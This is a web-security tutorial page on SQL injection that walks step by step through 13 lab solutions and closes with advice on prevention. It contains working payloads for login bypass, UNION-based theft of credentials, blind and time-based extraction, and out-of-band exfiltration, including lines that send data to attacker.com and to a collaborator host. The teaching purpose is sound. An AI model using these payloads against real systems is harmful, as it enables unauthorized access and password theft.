[Home](../README.md) / [All topics](README.md) / Injection

# SQL injection

> **In plain words:** Text typed into a page changes the question the site asks its database.

A website asks its database questions all day long. "Show me the gifts." "Is this password right?" SQL injection is what happens when you're allowed to finish the question. Ready to put words in its mouth?

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [A first example](#a-first-example) · [Types at a glance](#types-at-a-glance) · [Labs: in-band SQL injection](#labs-in-band-sql-injection) · [Labs: blind SQL injection](#labs-blind-sql-injection) · [Labs: out-of-band SQL injection](#labs-out-of-band-sql-injection) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (13)</b></summary>

1. [Hidden data in a WHERE clause](#lab-hidden-data-in-a-where-clause)
2. [Login bypass](#lab-login-bypass)
3. [Find the number of columns](#lab-find-the-number-of-columns)
4. [Find a column that accepts text](#lab-find-a-column-that-accepts-text)
5. [Read data from another table](#lab-read-data-from-another-table)
6. [Several values in one column](#lab-several-values-in-one-column)
7. [Visible error-based SQL injection](#lab-visible-error-based-sql-injection)
8. [Conditional responses](#lab-conditional-responses)
9. [Conditional errors](#lab-conditional-errors)
10. [Time delays](#lab-time-delays)
11. [Time delays and data](#lab-time-delays-and-data)
12. [Out-of-band interaction](#lab-out-of-band-interaction)
13. [Out-of-band data theft](#lab-out-of-band-data-theft)

</details>

## So, what is it?

SQL injection (SQLi) lets an attacker change the queries an application sends to its database. It can expose:

1. Passwords
2. Credit card details
3. Personal information

## Impact: why should you care?

This is one of the oldest tricks on the web, and it still hurts:

- Private data is read: passwords, cards, personal details.
- Data is changed or deleted.
- Logins are bypassed.
- In the worst case, the attacker controls the server.
- The company faces fines and loses trust.

## A first example

The page normally shows released gifts. The attacker sends:

```text
https://insecure-website.com/products?category=Gifts'+OR+1=1--
```

The database then receives:

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

- `'` closes the original text.
- `OR 1=1` is always true.
- `--` turns the rest into a comment.

As a result, unreleased products appear too.

## Types at a glance

| Type | How the answer comes back |
|---|---|
| In-band | Directly in the page |
| Blind | Through small differences or delays |
| Out-of-band | Through another channel, such as DNS |

## Labs: in-band SQL injection

Do the first two labs now. They're short, and you'll feel like a wizard.

The answer appears directly on the page.

### Lab: Hidden data in a WHERE clause

**Your goal:** Show products that are not released yet.

**The method:** `OR 1=1` is always true, and `--` cuts off the rest of the query.

**Let's do it, step by step**

1. Click a product category and find `category=` in the URL.
2. Change it to:

```sql
'+OR+1=1--
```

3. More products appear, including unreleased ones.

### Lab: Login bypass

**Your goal:** Log in as `administrator` without a password.

**The method:** The comment marker removes the password check from the query.

**Let's do it, step by step**

1. Open the login page.
2. Enter this username and any password:

```sql
administrator'--
```

3. You are logged in.

### Lab: Find the number of columns

**Your goal:** Learn how many columns the original query returns.

**The method:** `UNION` only works when both queries have the same number of columns.

**Let's do it, step by step**

1. Add one `NULL` to the category value:

```sql
'+UNION+SELECT+NULL--
```

2. An error appears. Add another `NULL`:

```sql
'+UNION+SELECT+NULL,NULL--
```

3. Continue until the error disappears. Count the `NULL` values.

**Another way:** use `' ORDER BY 1--`, `' ORDER BY 2--` and so on. The last number without an error is the answer.

### Lab: Find a column that accepts text

**Your goal:** Find where your text can appear.

**The method:** Text in a number column causes an error, so test one position at a time.

**Let's do it, step by step**

1. Find the number of columns first.
2. Put the word given by the lab in each position:

```sql
'+UNION+SELECT+'abcdef',NULL,NULL--
'+UNION+SELECT+NULL,'abcdef',NULL--
```

3. When there is no error and the word appears, you've found it.

### Lab: Read data from another table

**Your goal:** Get the administrator's password.

**The method:** Ask for the `users` table in the second half of the `UNION`.

**Let's do it, step by step**

1. Confirm that there are two text columns.
2. Send:

```sql
'+UNION+SELECT+username,+password+FROM+users--
```

3. Find the administrator's password on the page and log in.

### Lab: Several values in one column

**Your goal:** Read usernames and passwords with only one text column.

**The method:** Join both values with a separator.

**Let's do it, step by step**

1. Confirm that only the second column accepts text.
2. Send:

```sql
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

3. Split each result at `~` and log in as the administrator.

**Database differences**

- **Oracle** needs a table: `' UNION SELECT NULL FROM DUAL--`
- **MySQL** needs a space after `--`, or use `#`.
- More in the [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet).

### Lab: Visible error-based SQL injection

**Your goal:** Make an error message tell you the password.

**The method:** Ask the database to turn text into a number. It refuses and quotes the text in the error.

**Let's do it, step by step**

1. Find the `TrackingId` cookie in Burp and add a single quote. An error shows the query.
2. Add `--` to repair it. Then try a cast:

```sql
TrackingId=ogAZZfxtOKUELbuJ' AND CAST((SELECT 1) AS int)--
```

3. The error asks for a boolean, so make it a comparison:

```sql
TrackingId=ogAZZfxtOKUELbuJ' AND 1=CAST((SELECT username FROM users) AS int)--
```

4. The query is now cut off because it is too long. Remove the original ID and ask for one row:

```sql
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

5. The error shows `administrator`. Ask for the password:

```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

6. Log in with it.

## Labs: blind SQL injection

The page won't show you the answer, but it can still nod or shake its head. You ask yes-or-no questions.

### Lab: Conditional responses

**Your goal:** Find the administrator's password, one letter at a time.

**The method:** "Welcome back" appears only when your condition is true.

**Let's do it, step by step**

1. Check that you can control the message. The first shows it, the second doesn't:

```sql
TrackingId=xyz' AND '1'='1
TrackingId=xyz' AND '1'='2
```

2. Check that the table and the user exist:

```sql
TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```

3. Find the length. Raise the number until the message disappears. In this lab, it is 20:

```sql
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a
```

4. Send this to Intruder. Mark the position number and the last letter:

```sql
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
```

5. Use a **Cluster bomb** attack with 1 to 20, and a to z plus 0 to 9.
6. Add a **Grep - Match** rule for `Welcome back`. Put the matching letters in order and log in.

### Lab: Conditional errors

**Your goal:** Do the same when the page never changes.

**The method:** Cause a division by zero only when your guess is right. An error means "yes". This lab uses Oracle.

**Let's do it, step by step**

1. Add one quote. An error appears. Add two quotes and it disappears.
2. Confirm Oracle:

```sql
TrackingId=xyz'||(SELECT '' FROM dual)||'
```

3. Test the trick. The first causes an error, the second doesn't:

```sql
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

4. In Intruder, mark the position and the letter:

```sql
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

5. A 500 reply means the letter is right. Collect all 20 and log in.

### Lab: Time delays

**Your goal:** Make the database wait 10 seconds.

**The method:** If you can make it sleep, your code is running.

**Let's do it, step by step**

1. Find the `TrackingId` cookie.
2. Change it to:

```sql
TrackingId=x'||pg_sleep(10)--
```

3. The reply takes 10 seconds. That's your proof.

For MySQL, use `' AND SLEEP(10)-- -`.

> `OR SLEEP()` can run once for every row and may overload the database. Prefer `AND`.

### Lab: Time delays and data

**Your goal:** Read the password with a stopwatch.

**The method:** Wait only when the guess is right. A slow reply means "yes".

**Let's do it, step by step**

1. Test the idea. This one is slow, and `1=2` is fast:

```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```

2. In Intruder, mark the position and the letter:

```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='a')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

3. Send 1 request at a time, so the delays don't mix.
4. Sort by **Response received**. The slow replies are the right letters.
5. Put them in order and log in.

## Labs: out-of-band SQL injection

Here the database phones you with the answer. You need Burp Collaborator. Both labs use Oracle.

### Lab: Out-of-band interaction

**Your goal:** Make the database contact your server.

**The method:** An XML feature in Oracle looks up an external address.

**Let's do it, step by step**

1. Put this in the `TrackingId` cookie:

```sql
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//YOUR-COLLABORATOR/">+%25remote%3b]>'),'/l')+FROM+dual--
```

2. Send it and open the **Collaborator** tab.
3. Click **Poll now**. A DNS lookup proves the flaw.

### Lab: Out-of-band data theft

**Your goal:** Receive the password at your server.

**The method:** Place the password in front of your domain name. The lookup carries it to you.

**Let's do it, step by step**

1. Send:

```sql
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.YOUR-COLLABORATOR/">+%25remote%3b]>'),'/l')+FROM+dual--
```

2. Open **Collaborator** and poll. The password is the first part of the domain name.
3. Log in as the administrator.

### Other databases

On SQL Server, the same idea uses a DNS lookup. This is simplified, not ready to run:

```sql
'; exec xp_cmdshell('nslookup <DATA>.attacker.com') --
```

If the database is called `testdb`, your server sees `testdb.attacker.com`. Oracle can also use HTTP:

```sql
'; SELECT UTL_HTTP.REQUEST('http://attacker.com/?data=' || (SELECT user FROM dual)) FROM dual; --
```

## Mitigation: how do we fix it?

Good news: this one has a real cure. Here it is:

- **Use prepared statements** (parameterized queries). This is the main fix.
- Avoid building SQL by joining text.
- Validate type, length and allowed values.
- Give the database account the least access it needs.
- Hide detailed database errors.
- Use safe stored procedures without dynamic SQL.
- Add a WAF as a second layer.
- Keep the database and frameworks updated.

For commands and longer payloads, see [SQLMap and SQLi](09-sqlmap-and-sqli.md).

---

### Before you go

If you did the blind labs by hand, I'm impressed. Want the shortcuts? They're on the next page.

Previous: [Race conditions](07-race-conditions.md) | Next: [SQLMap and SQL injection commands](09-sqlmap-and-sqli.md)
